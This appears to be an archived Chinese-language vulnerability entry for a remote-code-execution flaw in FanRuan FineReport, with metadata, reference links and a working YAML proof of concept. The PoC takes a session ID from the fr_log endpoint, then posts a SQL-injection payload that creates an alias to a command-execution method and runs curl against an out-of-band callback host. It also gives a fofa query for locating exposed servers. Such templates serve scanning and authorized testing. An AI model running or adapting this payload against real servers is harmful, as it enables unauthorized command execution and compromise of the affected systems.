---
title: 'fanruan-finereport-fr-log-rce: 帆软 FineReport Fr Log Rce'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: 帆软FineReport报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fanruan-finereport-fr-log-rce.yaml
biupoc_url: https://poc.biu.life/ti/pHKnsm7CZzF99EaamQ03ma4EiLRW9j9dgWTCb5WJVBd-IYMFdW6RnsSAprMMXnfSsyFd6vskUDuW5X15jvS3o1Mls2Nh-PYQ2w819pN9iw
references:
- https://y4tacker.github.io/2024/08/14/year/2024/8/%E6%B5%85%E8%B0%88%E5%B8%86%E8%BD%AF%E5%9C%A8Windows%E4%B8%8B%E5%86%99%E6%96%87%E4%BB%B6RCE%E5%A7%BF%E5%8A%BF/
- https://github.com/zan8in/wy876-POC/blob/main/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8/%E5%B8%86%E8%BD%AF%E7%B3%BB%E7%BB%9FReportServer%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AF%BC%E8%87%B4RCE.md
- https://blog.csdn.net/lostnerv/article/details/132493086
- https://github.com/adminlove520/vulnerability/blob/main/F17-1%E5%B8%86%E8%BD%AF-FineReport-%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE.pdf
- https://help.fanruan.com/finereport-en/doc-view-991.html
- https://help.fanruan.com/finereport-en/doc-view-3978.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/FineReport/FineReport%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://eddieivan01.github.io/fr-v9_0/
- https://github.com/tzwlhack/Vulnerability/blob/main/%E5%B8%86%E8%BD%AF%20V9%E6%9C%AA%E6%8E%88%E6%9D%83RCE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_51295677/article/details/131789320
---

# fanruan-finereport-fr-log-rce: 帆软 FineReport Fr Log Rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pHKnsm7CZzF99EaamQ03ma4EiLRW9j9dgWTCb5WJVBd-IYMFdW6RnsSAprMMXnfSsyFd6vskUDuW5X15jvS3o1Mls2Nh-PYQ2w819pN9iw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：帆软FineReport报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="帆软-FineReport"

## PoC

```yaml
id: fanruan-finereport-fr-log-rce

info:
  name: 帆软 FineReport Fr Log Rce
  author: xpoc
  severity: critical
  verified: true
  description: |-
    fofa: app="帆软-FineReport"
  reference:
    - https://xz.aliyun.com/t/11064
  tags: finereport,rce
  created: 2023/06/23

set:
  oob: oob()
  oobHTTP: oob.HTTP
  nowtime: timestamp_second(0)
rules:
  r0:
    request:
      method: GET
      path: /WebReport/ReportServer?op=fr_log&cmd=fg_errinfo&fr_username=admin
    expression: response.status == 200 && response.body.bcontains(b"sessionID")
    output:
      search: '"op=widget&widgetname=widget9&sessionID=(?P<sessionID>.*?)\",\"type".bsubmatch(response.body)'
      sessionID: search["sessionID"]
  r1:
    request:
      method: POST
      path: /WebReport/ReportServer?op=fr_dialog&cmd=parameters_d&sessionID={{sessionID}}
      body: __parameters__={"LABEL1":"TYPE:","TYPE":"6;CREATE ALIAS RUMCMD FOR \"com.fr.chart.phantom.system.SystemServiceUtils.exeCmd\";CALL RUMCMD('curl {{oobHTTP}}');select msg, trace, sinfo, logtime from fr_errrecord where 1=1","LABEL3":"START_TIME:","START_TIME":"2020-08-11 00:00","LABEL5":"END_TIME:","END_TIME":"2020-08-11 16:41","LABEL7":"LIMIT:","LIMIT":2}
    expression: response.status == 200
  r2:
    request:
      method: GET
      path: /WebReport/ReportServer?_={{nowtime}}585&__boxModel__=true&op=page_content&sessionID={{sessionID}}&pn=1
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_fanruan-finereport-fr-log-rce-帆软-finereport-fr-log-rce.yaml`](../../pocs/2025/2025_fanruan-finereport-fr-log-rce-帆软-finereport-fr-log-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fanruan-finereport-fr-log-rce.yaml
- https://y4tacker.github.io/2024/08/14/year/2024/8/%E6%B5%85%E8%B0%88%E5%B8%86%E8%BD%AF%E5%9C%A8Windows%E4%B8%8B%E5%86%99%E6%96%87%E4%BB%B6RCE%E5%A7%BF%E5%8A%BF/
- https://github.com/zan8in/wy876-POC/blob/main/%E5%B8%86%E8%BD%AF%E6%8A%A5%E8%A1%A8/%E5%B8%86%E8%BD%AF%E7%B3%BB%E7%BB%9FReportServer%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AF%BC%E8%87%B4RCE.md
- https://blog.csdn.net/lostnerv/article/details/132493086
- https://github.com/adminlove520/vulnerability/blob/main/F17-1%E5%B8%86%E8%BD%AF-FineReport-%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96RCE.pdf
- https://help.fanruan.com/finereport-en/doc-view-991.html
- https://help.fanruan.com/finereport-en/doc-view-3978.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/FineReport/FineReport%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://eddieivan01.github.io/fr-v9_0/
- https://github.com/tzwlhack/Vulnerability/blob/main/%E5%B8%86%E8%BD%AF%20V9%E6%9C%AA%E6%8E%88%E6%9D%83RCE%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_51295677/article/details/131789320
